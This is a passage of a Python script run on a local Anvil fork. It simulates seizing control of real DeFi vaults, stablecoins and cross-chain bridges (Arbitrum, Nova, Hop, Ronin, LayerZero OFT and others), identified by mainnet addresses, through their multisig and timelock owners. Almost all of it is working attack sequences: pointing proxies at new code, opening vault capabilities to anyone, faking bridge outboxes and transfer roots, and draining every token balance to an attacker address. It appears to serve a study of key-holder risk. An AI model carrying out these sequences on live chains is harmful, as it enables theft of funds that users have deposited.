        sg_='settle(%s,(uint8,bytes),bytes)'%ORD; x=f.tx(ME,a,X(sg_,[ORD,'(uint8,bytes)','bytes'],[o,(0,b'\1'*65),b''])); step(['mint 1,000,000 USDx for nothing','redeem 1 USDx for all USDT'][n],x)
        if not x['ok']: print('   check',f.sc(a,'x()') if 0 else f.rpc('eth_call',[{'to':a,'data':X('checkSettlement(%s,(uint8,bytes),bytes)'%ORD,[ORD,'(uint8,bytes)','bytes'],[o,(0,b'\1'*65),b''])},'latest']))
    print('  USDx supply before',s0/1e18,'after',int(f.sc(U,'totalSupply()'),16)/1e18); after(a,b)
def usdm2(S):
    import run as RN
    G='0x74abe7805541c28f31953b3cda9711dc96278d29'; EX='0x352040dc5f272563a2d6e0ef7abcd567a7440e8f'; RN.SENDER[S]=EX; print('  sender listed',int(f.sc(G,'executorWhitelist(address)',(EX,)),16)); sn=f.rpc('evm_snapshot',[]); print(' A: four owner keys and the listed sender'); usdm(S); f.rpc('evm_revert',[sn])
    print(' B: four owner keys alone'); RN.SENDER[S]=ST; dis=E('setGuard(address)',Z); D=int(f.sc(G,'timelockDelay()'),16); print('  guard delay',D); step('guard off at once',r.ms(S,S,dis)); step('order the removal of the guard',r.ms(S,G,E('scheduleTimelockedOperation(address,bytes,uint8)',S,hb_(dis),0))); wait(D+60); step('guard off after the delay',r.ms(S,S,dis)); usdm(S); RN.SENDER.pop(S)
def bento2(S):
    a=one(S); T='0x17e66b1e0260c930bfa567ff3ab5c71794279b94'; p=pa(a); b=before(a); sg='executeTransaction(address,uint256,string,bytes)'; direct(S,T,E(sg,p,0,'upgrade(address,address)',hb_(upg(f,p,a))[4:]),'new code through its Timelock contract, at once'); drain(a,b)
def beacon2(S): PRI['USDY']={'address':'0x96f6ef951840721adbf46ac996b59e0235cb985c','decimals':18}; beacon(S)
def ronin(S):
    G='0x64192819ac13ef72bf6b5ae239ac672b43a9af08'; M='0x2cf3cfb17774ce0cfa34bb3f3761904e7fc3fadb'; M3='0xca11bde05977b3631167028862be2a173976ca11'; b=before(G); direct(S,M,E('upgradeTo(address)',M3),'new code for the bridge manager'); cs=[(G,False,hb_(E('upgradeTo(address)',DI)))]; step('it gives the gateway new code',f.tx(ME,M,'0x'+(keccak(text='aggregate3((address,bool,bytes)[])')[:4]+encode(['(address,bool,bytes)[]'],[cs])).hex())); drain(G,b)
def yo2(S):
    m=keccak(text='manage(address,bytes,uint256)')[:4]; tr=keccak(text='transfer(address,uint256)')[:4]; RA='0x9524e25079b1b04d904865704783a5aa0202d44d'
    for a in LOW[S]:
        b=before(a); direct(S,RA,E('setPublicCapability(address,bytes4,bool)',a,m,True),'open the vault to anyone')
        for s_,t in toks(a):
            if bal(t,a)>10: direct(S,RA,E('setPublicCapability(address,bytes4,bool)',t,tr,True),'and transfers of '+s_); step('anyone moves '+s_,f.tx(ME,a,E('manage(address,bytes,uint256)',t,hb_(E('transfer(address,uint256)',ME,bal(t,a))),0)))
        after(a,b)
def hop(S):
    a=one(S); T='0x22e3f828b3f47dacfacd875d20bd5cc0879c96e7'; b=before(a); W='0x'+'97'*20; f.rpc('anvil_setCode',[W,'0x00']); c=8453; ctl(S,T,[(a,E('setCrossDomainMessengerWrapper(uint256,address)',c,W))]); q=b['ETH']; print('  owed to the chain',int(f.sc(a,'chainBalance(uint256)',(c,)),16)/1e18)
    leaf=keccak(encode(['uint256','address','uint256','bytes32','uint256','uint256','uint256'],[1,ME,q,z,0,0,0])); step('anyone confirms a made-up batch',f.tx(ME,a,E('confirmTransferRoot(uint256,bytes32,uint256,uint256,uint256)',c,leaf,1,q,1))); step('and withdraws it',f.tx(ME,a,E('withdraw(address,uint256,bytes32,uint256,uint256,uint256,bytes32,uint256,uint256,bytes32[],uint256)',ME,q,z,0,0,0,leaf,q,0,[],1))); after(a,b)
def oftv2p(S):
    a=one(S); t=USDC; ep='0x'+f.sc(a,'lzEndpoint()')[-40:]; b=before(a); direct(S,a,E('setTrustedRemoteAddress(uint16,bytes)',110,hb_(ATT)),'new trusted sender'); path=hb_(ATT)+hb_(a); o=f.sc(a,'outboundAmount()'); print('  outbound',o if not isinstance(o,str) else int(o,16)/1e6); q=min(bal(t,a),int(o,16)) if isinstance(o,str) and len(o)>2 else bal(t,a); pl=b'\0'+bytes(12)+hb_(ATT)+q.to_bytes(8,'big'); step('its message releases',f.tx(ep,a,E('lzReceive(uint16,bytes,uint64,bytes)',110,path,1,pl))); after(a,b); print('     attacker got',bal(t,ATT)/1e6)
def karak(S): a=one(S); b=before(a); tlc(S,'0x275ac9c64ef372f528f7c87d3a987d1e3d76ca65',[('0x54e44dbb92dba848ace27f44c0cb4268981ef1cc',E('changeImplementationForVault(address,address)',a,DI))]); drain(a,b)
def nest65(S):
    a=one(S); b=before(a); T1='0x442fc59547ec00018a395c7416ed12d88a9082e6'; T2='0x34e8bb9e0fa50d63bfca1d8e83ddba0d9fd5c062'; m=keccak(text='manage(address,bytes,uint256)')[:4]; tlc(S,T1,[(T2,E('grantRole(bytes32,address)',keccak(text='PROPOSER_ROLE'),S))]); tlc(S,T2,[('0x4e9be1e46366e0f255ca7578467e3e0bbe7514de',E('setPublicCapability(address,bytes4,bool)',a,m,True))])
    for s_,t in toks(a): step('anyone moves '+s_,f.tx(ME,a,E('manage(address,bytes,uint256)',t,hb_(E('transfer(address,uint256)',ME,bal(t,a))),0)))
    after(a,b)
UE={'f06e95ef':'0x3fffbadaf827559da092217e474760e2b2c3cedd','7ae50886':'0x552603b4bc1f5e896af2854548d6380f45f1b4bf','a4c325e2':'0x44ec40d86b4643bd5110ed07be188f8473ad2d3a'}
UT={'f06e95ef':['0x8315177ab297ba92a06054ce80a67ed4dbd7ed3a','0xa3a7b6f88361f48403514059f1f16c8e78d60eec','0xcee284f754e854890e311e3280b767f80797180d','0x4dceb440657f21083db8add07665f8ddbe1dcfc0','0xc1ebd02f738644983b6c4b2d440b8e77dde276bd'],'7ae50886':['0xdf8755334ce7a73ccf6b581c02ea649ae3e864b3'],'a4c325e2':['0xb4968c66becc8fb4f73b50354301c1adb2abaa91']}
for p_,ts in UT.items(): LOW[next(m for m in I if m.startswith('0x'+p_))]={t:[] for t in ts}
FM=lambda p:next(m for m in I if m.startswith('0x'+p))
def ue(S):
    X_=UE[S[2:10]]; first=True
    for a in LOW[S]:
        b=before(a); p=pa(a)
        if not int(p,16): print('  ',a[:10],'no proxy admin'); continue
        print('  ',a[:10],'proxy admin',p,'owner','0x'+f.sc(p,'owner()')[-40:]); d=E('executeCall(address,bytes)',p,hb_(upg(f,p,a)))
        if first: step('a stranger',f.tx(ST,X_,d)); step('new code, one key short',r.ms(S,X_,d,short=True)); first=False
        step('new code',r.ms(S,X_,d)); drain(a,b)
OBX='0x'+'93'*20; BR1='0x8315177ab297ba92a06054ce80a67ed4dbd7ed3a'
def adr(a,s_):
    r_=f.sc(a,s_); return '0x'+r_[-40:] if isinstance(r_,str) and len(r_)==66 else ''
def council(S):
    X_='0x3fffbadaf827559da092217e474760e2b2c3cedd'; f.rpc('anvil_setCode',[OBX,O('OB','OB')]); d=E('executeCall(address,bytes)',BR1,hb_(E('setOutbox(address,bool)',OBX,True)))
    step('a stranger names an outbox',f.tx(ST,X_,d)); step('the Council names an outbox, one key short',r.ms(S,X_,d,short=True)); step('the Council names an outbox',r.ms(S,X_,d)); q=bal(None,BR1); step('it takes the ETH',f.tx(ME,OBX,E('say(address,address,address,uint256,bytes)',BR1,ME,ME,q,b''))); print('    bridge ETH before',q/1e18,'left',bal(None,BR1),'got',bal(None,ME)/1e18-10)
    def esc(gw,holder,names,cp=None):
        c=cp or adr(gw,'counterpartGateway()') or adr(gw,'l2Counterpart()'); print('  gateway',gw[:10],'holder',holder[:10],'counterpart',c)
        for s_,t in names:
            q=bal(t,holder)
            if not q: continue
            b0=bal(t,ME); m=E('finalizeInboundTransfer(address,address,address,uint256,bytes)',t,ME,ME,q,encode(['uint256','bytes'],[1,b''])); x=f.tx(ME,OBX,E('say(address,address,address,uint256,bytes)',BR1,c,gw,0,hb_(m))); print('     ',s_,q,x['ok'] or why(x),'left',bal(t,holder),'got',bal(t,ME)-b0,flush=True)
    TK=lambda *n:[(s_,PRI[s_]['address'].lower()) for s_ in n if s_ in PRI]; allt=[(s_,v['address'].lower()) for s_,v in PRI.items() if isinstance(v,dict) and v.get('address')]
    for g_ in('0xa3a7b6f88361f48403514059f1f16c8e78d60eec','0xcee284f754e854890e311e3280b767f80797180d'): esc(g_,g_,[(s_,t) for s_,t in allt if bal(t,g_)>0])
    esc('0xd92023e9d9911199a6711321d1277285e6d4e2db','0xd92023e9d9911199a6711321d1277285e6d4e2db',TK('WETH'))
    esc('0xd3b5b60020504bc3489d6949d545893982ba3011','0xa10c7ce4b876998858b1a9e12b10092229539400',[('DAI','0x6b175474e89094c44da98b954eedeac495271d0f')]); esc('0x84b9700e28b23f873b82c1beb23d86c091b6079e','0xa10c7ce4b876998858b1a9e12b10092229539400',[('sUSDS','0xa3931d71877c0e7a3148cb7eb4463524fec27fbd'),('USDS','0xdc035d45d973e3ec169d2276ddab16f1e407384f')])
    esc('0x0f25c1dc2a9922304f2eac71dca9b07e310e8e5a','0x0f25c1dc2a9922304f2eac71dca9b07e310e8e5a',[('wstETH','0x7f39c581f595b53c5cb19bd0b3f8da6c935e2ca0')]); esc('0x01cdc91b0a9ba741903aa3699bf4ce31d6c5cc06','0x36aff7001294dae4c2ed4fdefc478a00de77f090',[('GRT','0xc944e90c64b2c07662a292be6244bdf05cda44a7')])
    N_='0xc1ebd02f738644983b6c4b2d440b8e77dde276bd'; print('  Nova bridge rollup',adr(N_,'rollup()'),'owner',adr(adr(N_,'rollup()'),'owner()')); xo=adr(adr(N_,'rollup()'),'owner()'); d=E('executeCall(address,bytes)',N_,hb_(E('setOutbox(address,bool)',OBX,True))); step('Nova: the Council names an outbox',r.ms(S,xo,d)); q=bal(None,N_); step('Nova: it takes the ETH',f.tx(ME,OBX,E('say(address,address,address,uint256,bytes)',N_,ME,ME,q,b''))); print('    Nova ETH before',q/1e18,'left',bal(None,N_))
def second(S):
    BR='0xdf8755334ce7a73ccf6b581c02ea649ae3e864b3'; X_='0x552603b4bc1f5e896af2854548d6380f45f1b4bf'; G_='0x85001cc4867c5e1c22da4b79bb8852b9e2a06da0'; f.rpc('anvil_setCode',[OBX,O('OB','OB')]); d=E('executeCall(address,bytes)',BR,hb_(E('setOutbox(address,bool)',OBX,True)))
    step('a stranger names an outbox',f.tx(ST,X_,d)); step('the Safe names an outbox, one key short',r.ms(S,X_,d,short=True)); step('the Safe names an outbox',r.ms(S,X_,d)); q=bal(None,BR); step('it takes the ETH',f.tx(ME,OBX,E('say(address,address,address,uint256,bytes)',BR,ME,ME,q,b''))); print('    bridge ETH before',q/1e18,'left',bal(None,BR),'got',bal(None,ME)/1e18-10)
    c=adr(G_,'counterpartGateway()'); print('  gateway counterpart',c,'inbox',adr(G_,'inbox()'))
    for s_,v in PRI.items():
        if not(isinstance(v,dict) and v.get('address')): continue
        t=v['address'].lower(); q=bal(t,G_)
        if not q: continue
        b0=bal(t,ME); m=E('finalizeInboundTransfer(address,address,address,uint256,bytes)',t,ME,ME,q,encode(['uint256','bytes'],[1,b''])); x=f.tx(ME,OBX,E('say(address,address,address,uint256,bytes)',BR,c,G_,0,hb_(m))); print('     ',s_,q,x['ok'] or why(x),'left',bal(t,G_),'got',bal(t,ME)-b0,flush=True)
JOBS=[('7ae50886',second)]
FM=lambda p:next(m for m in list(LOW)+list(N['I']) if m.startswith('0x'+p))
try:
    r=Run(f); f.rpc('anvil_setBalance',[ME,hex(10**19)]); O=lambda n,c_:json.load(open(f'fx/out/{n}.sol/{c_}.json'))['deployedBytecode']['object']; f.rpc('anvil_setCode',[DI,O('D','D')]); f.rpc('anvil_setCode',[AY,O('Y','A')])
    for p,j in JOBS:
        if sys.argv[1:] and p not in sys.argv[1:]: continue
        S=FM(p)
        if S not in I:
            o_=f.sc(S,'getOwners()')[2:]; ow_=['0x'+o_[128+64*i+24:192+64*i] for i in range(int(o_[64:128],16))]; t_=f.sc(S,'getThreshold()'); t_=t_ if isinstance(t_,str) and len(t_)>2 else f.sc(S,'required()'); I[S]=(int(t_,16),ow_); cs_={x:f.rpc('eth_getCode',[x,'latest']) for x in ow_}; KD.update({x:'eoa' for x in ow_ if len(cs_[x])<4 or cs_[x].startswith('0xef0100')}); print('  owners with code',[x for x in ow_ if x not in KD])
        sn=f.rpc('evm_snapshot',[]); 
        try: nk=len(keys(S))
        except Exception as e: print('##',p,'OWNERS',repr(e)[:150],[(o,KD.get(o)) for o in I[S][1]]); continue
        print('##',p,nk,'keys, guard',slot(S,'0x4a204f620c8c5ccdca3fd54d003badd85ba500436a431f0cbda4f558c93c34c8')[-8:],flush=True)
        try: j(S)
        except Exception as e: print('  FAILED',repr(e)[:300],traceback.format_exc()[-300:].replace(chr(10),' | '))
        f.rpc('evm_revert',[sn])
finally: print('END'); f.close()
